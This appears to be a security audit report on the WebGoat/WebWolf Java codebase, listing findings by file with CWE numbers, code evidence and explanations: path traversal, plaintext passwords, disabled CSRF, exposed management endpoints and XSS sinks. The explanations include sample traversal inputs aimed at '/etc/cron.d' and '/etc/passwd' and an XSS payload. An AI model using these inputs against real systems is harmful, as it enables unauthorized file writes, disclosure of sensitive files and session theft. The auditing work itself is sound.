- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```
error = ExceptionUtils.getStackTrace(e);
```
- **Explanation**: The raw stack trace of any exception (including internal class names, file paths, and library versions) is returned in the JSON response to the caller. This leaks implementation details that can aid an attacker in crafting further exploits. A generic error message should be returned instead.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload via unsanitized original filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The attacker-controlled `multipartFile.getOriginalFilename()` is used directly in `Path.resolve()` without stripping directory components or validating the result stays within `destinationDir`. A filename like `../../../etc/cron.d/evil` (or an absolute path) resolves outside the intended upload directory, allowing arbitrary file write/overwrite (and `Files.deleteIfExists` can delete existing files). This can lead to overwriting application files, cron jobs, or other sensitive files with attacker-controlled content.

### [MEDIUM] Server file-system location disclosure
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:68`
- **CWE**: CWE-200
- **Evidence**:
```
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint returns the absolute server-side upload directory path to any caller (no authentication/authorization check). This leaks internal filesystem layout, aiding further attacks such as path traversal or targeted file access.

### [LOW] Username-derived path and link construction without sanitization
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:86`
- **CWE**: CWE-22
- **Evidence**:
```
var destinationDir = new File(fileLocation, username);
```
- **Explanation**: The authenticated username is concatenated into the filesystem path and into the `files/%s/%s` link without validation. If a username contains path separators or `..` segments, the upload directory and generated links can escape the intended base directory, enabling writes/reads outside the per-user folder.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [SEVERITY] HIGH Path traversal / arbitrary file read via `/files/**` resource handler
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The handler exposes the configured `fileLocation` directory over HTTP at `/files/**`. The `**` pattern captures the remainder of the URL and Spring's resource handler resolves it against the `file:///` location without normalizing or rejecting `..` segments, so a request such as `/files/../../etc/passwd` (or encoded variants) can escape the intended directory and read arbitrary files readable by the application process. Impact: unauthorized disclosure of sensitive files (credentials, config, source, OS files).

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF protection removes the anti-forgery token check for all state-changing requests. An attacker can craft cross-site requests (e.g., forms or fetches) that trigger authenticated actions such as file uploads, file deletion, or request creation on behalf of a logged-in user, since the browser will automatically attach the session cookie.

### [HIGH] Plaintext password encoder (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: The application authenticates using a no-op password encoder, meaning passwords are stored and compared in plaintext. Anyone who obtains the user store (database, logs, backups) can read all credentials, and any password-handling path that relies on this encoder provides no protection. This is a fundamental authentication weakness.

### [MEDIUM] Unauthenticated POST access to sensitive endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306
- **Evidence**:
```
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: POST requests to `/files` and `/requests` are permitted without authentication. An unauthenticated attacker can submit file uploads and create requests, potentially leading to arbitrary file writes, resource exhaustion, or injection into downstream processing, depending on what those endpoints do.

### [LOW] Unauthenticated GET access to file-related endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-43`
- **CWE**: CWE-284
- **Evidence**:
```
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
```
- **Explanation**: GET requests to `/files/**` and `/fileupload/**` are permitted without authentication. If these endpoints serve or expose stored files, unauthenticated users can read files that should be restricted to authenticated users.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [MEDIUM] Password stored without hashing/encoding in the service layer
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:31`
- **CWE**: CWE-256 (Plaintext Storage of a Password)
- **Evidence**:
```
public void addUser(final String username, final String password) {
  userRepository.save(new WebWolfUser(username, password));
}
```
- **Explanation**: The raw password is handed to `WebWolfUser` and persisted via `userRepository.save(...)` with no hashing, salting, or encoding anywhere in this service. If `WebWolfUser`/`UserRepository` persist the value as-is (as is typical for this code path), credentials are stored in cleartext, exposing all user passwords to anyone with read access to the repository/database. Passwords should be hashed (e.g., BCrypt/Argon2) before storage.

Note: the exact storage behavior depends on `WebWolfUser` and `UserRepository`, which are not shown; the weakness is that this service performs no protection of the password itself.

## src/main/resources/application-webgoat.properties

### [HIGH] Management endpoints expose environment and config properties
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` endpoints expose the full environment and application configuration, including any secrets injected via environment variables (e.g., `WEBGOAT_KEYSTORE_PASSWORD`, `WEBGOAT_OAUTH_CLIENTSECRET`, datasource credentials). Combined with the default exposure and no explicit authorization restriction shown, any network-reachable client can read these endpoints and harvest credentials.

### [MEDIUM] Stack traces and health details always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
```
- **Explanation**: `include-stacktrace=always` returns full stack traces (internal class names, file paths, framework internals) to any client that triggers an error, aiding reconnaissance. `show-details=always` on the health endpoint discloses internal component status/details. Both are information-disclosure weaknesses.

### [MEDIUM] Hardcoded default SSL keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The default keystore password is the well-known literal `password`. If the environment variable is not set, the bundled keystore (`classpath:goatkeystore.pkcs12`) is protected by a publicly known credential, allowing anyone to extract the private key and impersonate the server over TLS.

### [LOW] Default OAuth client credentials in source
- **File**: `src/main/resources/application-webgoat.properties:84`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: The defaults are `dummy`, so they are not real secrets, but the file ships a default OAuth registration with placeholder credentials; if deployed without overriding, the app silently runs with a non-functional/insecure OAuth configuration rather than failing closed. This is a weakness in fail-safe behavior rather than a leaked secret.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credential in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password is embedded in browser-delivered JavaScript, so any user or attacker who can read the page/source can extract it and reuse it to authenticate as the hardcoded user.

### [MEDIUM] Access and refresh tokens stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Tokens are persisted in web storage, where any script running on the page can read them. If an XSS or other script-injection flaw exists, an attacker can steal the access token and refresh token and use them to impersonate the user or obtain new tokens.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] Unsanitized HTML rendering of server-provided feedback/output (XSS)
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},
```
- **Explanation**: `feedback` comes from the server response (`data.feedback`) and is injected via `.html()` after only a backslash-stripping transform. The `removeSlashesFromJSON` regex (`/\\(.)/g`) does not sanitize markup, and `polyglot.t()` does not escape HTML. If the server reflects attacker-controlled input (e.g., in injection/reflection lessons where the output echoes the submitted payload), an attacker can supply `<script>`/`<img onerror=...>` payloads that execute in the page context, enabling session theft or further exploitation.

### [HIGH] Unsanitized HTML rendering of server-provided output (XSS)
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:180`
- **CWE**: CWE-79
- **Evidence**:
```
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: Same sink as above — `output` from the server response is written with `.html()`. Output in these lessons is typically the echoed result of the attacker's own submitted data, so a crafted payload (e.g., `<img src=x onerror=alert(1)>`) submitted through the attack form is rendered as live HTML/JS in the page.

### [MEDIUM] Unsanitized HTML rendering of lesson content (XSS)
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```
this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The lesson `content` from the model is injected via `.html()` with no sanitization. If the content source is influenced by user-controlled data (e.g., dynamically generated lesson content or a compromised/malicious content endpoint), arbitrary HTML/JS executes in the application context.
